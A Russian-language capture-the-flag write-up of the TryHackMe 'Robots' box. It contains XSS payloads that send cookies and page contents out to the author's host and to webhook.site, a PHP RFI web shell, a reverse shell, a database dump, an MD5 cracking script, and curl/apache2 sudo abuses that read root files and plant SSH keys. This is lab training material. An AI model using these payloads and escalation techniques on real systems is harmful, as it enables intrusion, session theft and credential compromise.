---
notion_id: 442ec04b10af8047be1ec613c29eb530
title: "Robots"
---

Weaponization

# Начало

![img](images/ace66217_image.png)

Тачка из THM. 
</p>

<h3>
Recon 
</h3>

Запускаю nmap для поиска и определения портов и версий сервисов что там висят 
</p>

![img](images/d13f14b6_image.png)

При переходе на [http://10.114.180.250/robots.txt](http://10.114.180.250/robots.txt) можно увидеть редиректы на: 
</p>

```txt
Disallow: /harming/humans
Disallow: /ignoring/human/orders
Disallow: /harm/to/self
```

Из трех только `/harm/to/self` пропускает нас, а остальные дают 403 
</p>

![img](images/55a8a70c_image.png)

На етой странице мы можем логиниться и входить

Переходим на страницу регистрации, тут висит подсказка о методе генерации пароля. Сервер берет наше usermane добавляет число/месяц нашей днюхи и генерирует его в md5 хеш формта

![img](images/56669ed5_image.png)

Еще одна странность вот ето надпись: <i>**An admin monitors new users.**</i>

В обещем логинимся и нас перекидывает в начальную страниицу, зная свой пароль мы пробуем войти туда.  Нужно воспользоваться любым генератором хеша 
</p>

![img](images/23936f90_image.png)

Генерируем и отправляем 
</p>

![img](images/5ecc0fc0_image.png)

![img](images/7bc16477_image.png)

Сервер принял наш пароль и перенаправил на страницу `http://robots.thm/harm/to/self/index.php` ,  и выдал мне `PHPSESSID:pvo3n5462kk17dcsteb9aqthnh` Тут можно видеть историю входа пользователей. 
</p>

![img](images/08e39f88_image.png)

При клике на Server info можно увидеть следующию инфу о ней. 
</p>

![img](images/6fb5615a_image.png)

Я попробую протестировать на уязвимости страницу входа, меня смущет формулировака что админ следит за новыми пользователями, скорее тут есть бот какой-то что можно тригернуть.

 Я попробовала проверить на sql инъекцию, сервер екранирует кавычки. Я попробовала отправить также такого формата запрос `/*…*/ ` и войти все успешно. 
</p>

![img](images/0a8eddd9_image.png)

 Далее пробую на xss. Я подствила в поле username `<script>alert(1)</script>` далее отпрвила на сервер.  Регистарция прошла успешно. Далее сгенерировав хеш md5 вошла и  мне прилетел алерт.  Мы обнаружили xss.  
</p>

![img](images/ab1605d7_image.png)

### Weaponization

Дальше нужно понять как можно его раскрутить и понять какого типа xss. А можно, точнее нужно  попытаться украсть админсике куки, раз он следит за нами 
</p>

![img](images/3d97d8b8_image.png)

Пишем пайлод который читает куки и отправляет на наш сервер поднятый у нас локально. 
</p>

Stored XSS подтверждён 
</p>

![img](images/bd826d40_2feebe55-9933-4f67-9c44-c7dcb3623bb8.png)

При попытки отправить такой пайлод, сервер выдает ошибку, я попродую его закодировать в url  
</p>

```javascript
<img src="http://picsum.photos/200/200"
     onload="new Image().src='http://192.168.184.8:8000/c?'+encodeURIComponent(document.cookie)">  
```

У меня не получаслось как-то достучаться, поетому я восполбзовалаьс webhooks и отправила следующий запрос

```javascript
<img src=x onerror="new Image().src='https://webhook.site/82f33c44-c270-4284-97ec-a42bc88301ce?c='+encodeURIComponent(document.cookie)">
```

И сервер вернул мне ответ, но там путо  
</p>

![img](images/679b665c_image.png)

Я поняла в чем была моя ошибка, случайно перепутала и написала свой ип как `198.168.184.8 `вместо` 192.168.184.8` .  Но все равно получаю ошибку об отсутвии страницы 
</p>

![img](images/1b006506_image.png)

После множественных поПЫТОК получилось подобрать нужный пайлод; 
</p>

```javascript
<img src=x onerror="fetch('/harm/to/self/index.php',{credentials:'include'}).then(r=>r.text()).then(t=>new Image().src='http://192.168.184.8:8000/i?'+encodeURIComponent(btoa(unescape(encodeURIComponent(t)))))">
```

Сервер вернул ответ 
</p>

![img](images/b49fc675_image.png)

Если раскодировать его то получим следующее: 
</p>

![img](images/9fc3c9ea_image.png)

Мы тут видим список пользователей, думаю ето админский интерфейс. Нужно как-то получить его куки чтобы можно было войти на админ панель. Но проблема такая извлечь стандартную сессионную куку PHP (`PHPSESSID`) напрямую через JavaScript при наличии XSS обычно невозможно, если она защищена флагом HttpOnly, так как этот флаг блокирует доступ к куке через `document.cookie` .

Я поняла в чем дело, если правильно понимаю, мы может бота с помощью fetch и доп jsa перенаправить в `http://robots.thm/harm/to/self/server_info.php` а там висит такая хуйня: HTTP_COOKIE PHPSESSID=tp0is1lpb5bk25cqr7u9nlosps

![img](images/1914b6ed_image.png)

Можно просто куку админа взять оттуда, чтобы не столкнуть с ошибкой 412 из-за длины ответа, так как php info огромен, решено вырезать нужную часть где все интересное рендерится, вот тут: `<td class="e">HTTP_COOKIE </td>`

![img](images/a14d499c_image.png)

```javascript
<img src=x onerror="fetch('/harm/to/self/server_info.php',{credentials:'include'}).then(r=>r.text()).then(t=>{const d=new DOMParser().parseFromString(t,'text/html');let v='';d.querySelectorAll('tr').forEach(tr=>{if(tr.querySelector('td.e')&&tr.querySelector('td.e').textContent.trim()==='HTTP_COOKIE'){v=tr.querySelector('td.v')?.textContent.trim()||''}});new Image().src='http://192.168.184.8:8000/cookie?d='+encodeURIComponent(btoa(v))})">
```

Отлично мы получили от сервера ответ: 
</p>

`10.114.180.123 - - [26/Dec/2026 22:24:36] code 404, message File not found
10.114.180.123 - - [26/Dec/2026 22:24:36] "GET /cookie?d=UEhQU0VTU0lEPWpydGtwZnBpYmZsYzZyZ21wZmdydTAyZ240 HTTP/1.1" 404 -`

![img](images/f8139734_image.png)

Далее полученное значение` UEhQU0VTU0lEPWpydGtwZnBpYmZsYzZyZ21wZmdydTAyZ240  `декодируем из base64. 
</p>

![img](images/448df20b_image.png)

Полученный ответ подставляем с помощью **Cookie Editor **и обновляем страницу 
</p>

![img](images/625c73b4_image.png)

Ура у нас админ панелька, так как видим список всех пользователей.  У нас есть кука админская, можно теперь перебрать и попытаться найти скрытые каталоги, что доступны админу.  Ендпоинты которые в начале нам возвращали 403 также не впускают нас `/harming/humans` и    `ignoring/human/orders` 
</p>

Запускаю ffuf с помощью следующей команды: 
</p>

```bash
 ffuf -u http://robots.thm/harm/to/self/FUZZ \
  -w /usr/share/wordlists/dirb/common.txt \
  -H "Cookie: PHPSESSID=jrtkpfpibflc6rgmpfgru02gn4" \
  -e .php,.html \     
  -mc 200,301,302,403 \
  -t 50
```

Вот и вывод, меня больше интерсует `admin.php` и `config.php`

![img](images/caf64b2a_image.png)

Ендпонит `http://robots.thm/harm/to/self/config.php` пуст 
</p>

А в `http://robots.thm/harm/to/self/admin.php`  видим поле для ввода url и отпрвки запроса, тут попахивает SSRF 
</p>

![img](images/5a9ed4cd_image.png)

**SSRF (Server-Side Request Forgery, подделка серверных запросов)** — <i>это уязвимость веб-приложений, при котором  мы можем заставляет сервер отправить запрос от своего имени к внутренним сервисам, локальному хосту или внешним системам. </i>

Чтобы проверить свои догадки запускаю питон сервер для получения запросов от сервера на порту 8090:  `python3 -m http.server 8090` 
</p>

Далее для подтверждения уязвимости в качестве целевого адреса был указан URL моего локального сервера.  В логах сервера зафиксирован входящий запрос с IP-адреса инфраструктуры приложения, что доказывает возможность инициации произвольных серверных запросов и подтверждает наличие SSRF.

![img](images/0e4bfb99_image.png)

![img](images/3e2006d4_image.png)

При этом на самой странице в браузере появилась ошибка, раскрывающая критическую информацию о структуре проекта и серверном окружении.

![img](images/c6673128_image.png)

А из  неё виден абсолютный путь к файлу `/var/www/html/harm/to/self/admin.php` (40 строка). Еще конфигурация путей сервера (`include_path='.:/usr/local/lib/php'`) и то, что ссылка передаётся напрямую в функцию `include()`.   То что PHP пытается подключить файл по HTTP через `include()`, указывает на потенциальную уязвимость **Remote File Inclusion (RFI)**. 
</p>

**Remote File Inclusion — **<i>это критическая уязвимость веб-приложений, при которой мы можем заставить  сервер загрузить и выполнить вредоносный файл со своего внешнего сервера. </i>

Мне удалось прогрузить на сервер свой файл, что указывает на подтверждённый RFI. Далее нужно расскуртить ето до RCE. Поетому создаю простой php файл со следующим содержнием: `<?php system($_GET['cmd']); ?>` и закачиваю на север. 
</p>

Оно успешно прогрузилось. Но на странице браузера появилась новая ошибка так как `system($_GET['cmd'])` выполнился **без параметра. Ето подтверждает**, что `include()` действительно загрузил и выполнил наш PHP-файл иначе ошибки `system()` не было бы.

![img](images/e5928d1d_image.png)

Поетому отправляем такой запрос: `http://192.168.184.8:8090/izi.php?cmd=id` . Но все равно получаю ошибку… 
</p>

Причина ошибки: так как оно выполняется в контексте файла admin.php. `$_GET` берётся из запроса к `admin.php`, а не из URL, переданного в `include()`. Поэтому `$_GET['cmd']` остаётся `null`, и `system()` падает с `ValueError`

Поетому обновляю содержимое izi.php на `<?php system('id'); ?>` .  Далее повторно отправляю запрос на сервер.

 Все сработало без ошибок, можно увидеть вывод успешно вываленной команды!  `uid=33(www-data) gid=33(www-data) groups=33(www-data)  ` Вид из burp 
</p>

![img](images/9a8847ed_image.png)

**RCE подтверждён.**

### Exploitation

Для выполнения произвольных команд нужна загрузка полноценного веб-шелла (я буду юзать Monkey Shell) и получение reverse shell. Нужно просто указать свой IP/PORT загрузить на сервер файл  revers.php. Предадительно отркы нужнвй порт для полечения конекта. 
</p>

![img](images/b3fca469_image.png)

Отправляю запрос и через пару многновений получаю реверс шелл` www-data@robots:/$`

![img](images/69451089_image.png)

урааа!

<h3>
 N**etwork pivot**
</h3>

Я в оболочке вижу файл `.dockerenv` ето значит мы в контейнере

![img](images/1cb476d8_image.png)

Закидываю linpeas  помощью curl в /tmp. Запускаю и жду. 
</p>

Выяснилось, что в файле `/var/www/html/harm/to/self/config.php` хранятся учётные данные от базы данных, которая находится на соседнем хосте `web`. При этом наш текущий контейнер имеет имя `robots.thm` 
</p>

![img](images/4fa19184_image.png)

Можно попробовать подключиться к нему кредами: 
</p>

```bash
 $servername = "db";
 $username = "robots";
 $password = "q4qCz1OflKvKwK4S";
 $dbname = "web";
```

Но проблема такая что в контейнере нет клиента **`mysqli`**** ,  **но у нас есть php поетому смотрим  что есть чтобы подключиться к бд. Грепаем:` php -m | grep -i -E 'mysql|pdo’` 
</p>

![img](images/7613e103_image.png)

Вывод нам показывает что есть  `pdo_mysql` . PDO(PHP Data Objects) — это абстрактный слой доступа к БД в PHP. Далее с его помощью пробуем конектиться: 
</p>

```bash
php -r '
$pdo = new PDO("mysql:host=db;dbname=web;charset=utf8mb4", "robots", "q4qCz1OflKvKwK4S", [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
]);
echo "Connected\n";
foreach ($pdo->query("SHOW TABLES") as $row) {
    echo $row["Tables_in_web"] . "\n";
}
'
```

Коннект успешен и show tables успешен  на выводе видим: 
</p>

```bash
Connected
logins
users
```

Дальше дампим: 
</p>

```bash
php -r '
$pdo = new PDO("mysql:host=db;dbname=web;charset=utf8mb4", "robots", "q4qCz1OflKvKwK4S", [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
]);
foreach ($pdo->query("SHOW TABLES") as $t) {
    $table = array_values($t)[0];
    echo "=== $table ===\n";
    foreach ($pdo->query("SELECT * FROM `$table`") as $row) {
        print_r($row);
    }
}
'
```

И получаем новые креды зарегистрированных пользователей: 
</p>

![img](images/29f00275_image.png)

Меня больше заинтересовал юзер `rgiskard,` так как он пользователь не зарегистрированный в приложении, но у него есть креды, ето намек. Зная алгорит хеширования, дехешируем и получаем валидный pass  
</p>

![img](images/2efcce85_image.png)

Пишем простой питон скрипт для хеша; `dfb35334bf2a1338fa40e5fbb4ae4753
`и  получаем нужный нам пароль. Важный момент пароль = хеш md5(name + ddmm), а в бд ещё в хеше md5. В  БД лежит **двойной MD5 хешированный пароль. **

```py
import hashlib

target = "dfb35334bf2a1338fa40e5fbb4ae4753"
username = "rgiskard"

for d in range(1, 32):          # день 01–31
    for m in range(1, 13):      # месяц 01–12
        candidate = f"{username}{d:02d}{m:02d}"   # username + DDMM
        if hashlib.md5(candidate.encode()).hexdigest() == target:
            print("FOUND:", candidate)
```

Вот и пароль `DOUBLE MD5, plain: rgiskard2209 pass: b246f21ff68cae9503ed6d18edd32dae. `Я попробовла войти по ssh. Не вышло, конект все время падал. Вот ето наш хост` 172.18.0.3    robots.thm robots` , а вот ето соседний `172.18.0.2    db`

Поетому сканируем открые порты  на хосте `172.18.0.2`  и  видим что есть открый порт `3306` 
</p>

```bash
for p in 22 2222 2200 3306 80 443; do
  (echo > /dev/tcp/172.18.0.2/$p) 2>/dev/null && echo "172.18.0.2:$p open"
done
##########################################################################
172.18.0.2:3306 open
```

Я неправильно ввела пароль поэтому он и падал. Успешно получилось подключиться по ssh.   `ssh rgiskard@robots.thm`

![img](images/d99ceb21_image.png)

User.txt нужно получить.  Подсказа от `sudo -l `

```bash
sudo -l 
Matching Defaults entries for rgiskard on ubuntu-jammy:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin, use_pty
User rgiskard may run the following commands on ubuntu-jammy:
    (dolivaw) /usr/bin/curl 127.0.0.1/* 
rgiskard@ubuntu-jammy:~$ hostname
ubuntu-jammy
```

Мы тут видим что пользователь наш текущий  `rgiskard `может от имени `dolivaw` использовать `culr`  в локальной сети.  Точнее говоря: `rgiskard` может от имени пользователя `dolivaw` запускать `/usr/bin/curl`, и хотя параметры команды ограничены `127.0.0.1/*`, это ограничение можно обойти, что позволяет читать или записывать произвольные файлы с правами пользователя `dolivaw`, а также обращаться к локальным сетевым сервисам

Правило `sudoers` , оно ограничивает только **первый аргумент** команды `curl` адресом `127.0.0.1/`, но `curl` поддерживает опцию `-K`, которая загружает параметры из конфигурационного файла. В конфигурационном файле можно указать произвольный `url` и `output`, и эти параметры не проверяются правилом `sudoers` . Поетому я пробую прочитать  директории юзера `dolivaw` и `vagrant`

![img](images/c22de7e8_image.png)

<h4>
 Получение user.txt
</h4>

У меня не вышло с первого раза? потому что я отправила такого формата зпрос: 
</p>

```bash
printf 'url = "file:///home/dolivaw/.bash_history"\n' > /tmp/c
sudo -u dolivaw /usr/bin/curl 127.0.0.1/ -s -K /tmp/c
```

Главная причина не выполнения в том что нет файла `.bash_history` либо он не принадлежит `dolivaw` либо его не сущуствует.  Первая команды и вторая - они идентичны. 
</p>

```bash
cat > /tmp/cfg <<'EOF'
url = file:///home/dolivaw/user.txt
EOF
chmod 644 /tmp/cfg
```

Далее с помощью курла подгружаю конфиг и курл выполняет его
`sudo -u dolivaw /usr/bin/curl 127.0.0.1/ -o /dev/null -K /tmp/cfg`

На выхолопе получаю флаг! ура получилось. 
</p>

![img](images/69d68b6c_image.png)

### PrivEsc: получение dolivaw

Дальше нам нужно как-то поднять свои права поэтому пробую прочитать файл c ssh-ключами. 
</p>

Чтобы все сработало просто автоматизирую процесс, создаю файл и только там переписываю адрес url. 
</p>

```bash
 for f in .ssh/id_rsa .ssh/id_ed25519 .ssh/id_ecdsa .ssh/authorized_keys .bash_history .profile .bash_logout .sudo_as_admin_successful; do
  cat > /tmp/cfg <<EOF
url = file:///home/dolivaw/$f
EOF
  chmod 644 /tmp/cfg
  echo "=== $f ==="
  sudo -u dolivaw /usr/bin/curl 127.0.0.1/ -o /dev/null -K /tmp/cfg 2>&1 | grep -v "Total\|Dload\|--:--"
```

На получаем ошибки двух типов: 
</p>

<ul>
<li>
**`curl: (37) Couldn't open file /home/dolivaw/.ssh/id_rsa`** -  файла не существует (или недоступен для чтения). Так отработали `id_rsa`, `id_ed25519`, `id_ecdsa`, `.bash_history`, `.sudo_as_admin_successful`.
</li>
<li>
Вот такую `<title>403 Forbidden</title> </head><body> <h1>Forbidden</h1>
You don't have permission to access this resource.</p>` Это означает, что файл (или как минимум директория `.ssh`) **существует**, но curl по какой-то причине не отдал его как `file://`, а запрос ушёл на локальный веб-сервер. 
</li>
</ul>

Главный вывод — **`.ssh`**** у ****`dolivaw`**** есть**, значит запись в `authorized_keys` через `output` должна сработать

![img](images/5454547d_image.png)

Сначала  генерируем публичный ключ: 
</p>

```bash
ssh-keygen -t ed25519 -f /tmp/mykey -N ""
cp /tmp/mykey.pub /tmp/mypubkey
chmod 644 /tmp/mypubkey
```

Далее создаём конфиг, где `url` - наш публичный ключ, а `output`  ето `authorized_keys` пользователя `dolivaw` 
</p>

```bash
cat > /tmp/cfg2 <<'EOF'
url = file:///tmp/mypubkey
output = /home/dolivaw/.ssh/authorized_keys
EOF
chmod 644 /tmp/cfg2
```

Последний шаг запускаем `curl `от `dolivaw` . 
</p>

```bash
sudo -u dolivaw /usr/bin/curl 127.0.0.1/ -o /dev/null -K /tmp/cfg2
```

Почему ето вообще срабатывает? Так как `curl` читает `/tmp/mypubkey` и записывает его содержимое в `/home/dolivaw/.ssh/authorized_keys` от имени `dolivaw`  sudoers это  также пропускает, потому что первый аргумент по-прежнему `127.0.0.1/`

Финальный штрих провеверяем записался ли ключ 100%?

```bash
cat > /tmp/cfg3 <<'EOF'
url = file:///home/dolivaw/.ssh/authorized_keys
EOF
chmod 644 /tmp/cfg3
sudo -u dolivaw /usr/bin/curl 127.0.0.1/ -o /dev/null -K /tmp/cfg3
```

Да на выводе видим что ключ успешно записался! Поэтому пробуем подключиться по ssh с помощью ключа…Так как мы уже внутри машины просто подключаемся по локальному IP.

```bash
ssh -i /tmp/mykey dolivaw@127.0.0.1
```

Пару мгновений и я в `dolivaw`!  Читаем user.txt и получаем флаг

![img](images/7d1436a2_image.png)

### Root: чтение root.txt

Вывод  `sudo -l` , говорит нам что пользователь `dolivaw` может запускать ` /usr/sbin/apache2` без пароля. Если мы посмотрим какие suid биты имеет ` /usr/sbin/apache2` то можм увидеть он владелец root `-rwxr-xr-x 1 root root 758672 Jul 17  2024 /usr/sbin/apache2`

```bash
dolivaw@ubuntu-jammy:/home$ sudo -l
Matching Defaults entries for dolivaw on ubuntu-jammy:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin, use_pty

User dolivaw may run the following commands on ubuntu-jammy:
    (ALL) NOPASSWD: /usr/sbin/apache2

```

Apache поддерживает опцию `-C`, позволяющую передать директиву в командной строке. Директива `Include `загружает указанный файл как конфигурационный; если файл не является 
конфигом Apache, сервер выдаёт сообщение об ошибке, содержащее первую 
строку файла. Поскольку apache2 запущен через sudo и не сбрасывает 
привилегии, чтение происходит от имени root
Вот тут подробная информация и гайд [https://gtfobins.org/gtfobins/apache2/](https://gtfobins.org/gtfobins/apache2/)  
</p>

![img](images/acea01a8_image.png)

```bash
apache2 -C 'Define APACHE_RUN_DIR /' -C 'Include /path/to/input-file’
```

Вводим следующую команду: 
</p>

```bash
sudo /usr/sbin/apache2 -C 'Define APACHE_RUN_DIR /' -C 'Include /root/root.txt'
```

И на выводе получаем флаг! Получилось! root.txt  у нас `Invalid command 'THM{2a279561f5eea907f7617df3982cee24}', perhaps misspelled or defined by a module not included in the server configuration`

![img](images/4cf18689_image.png)

На етом все 
</p>

![img](images/7a7cdd6b_image.png)

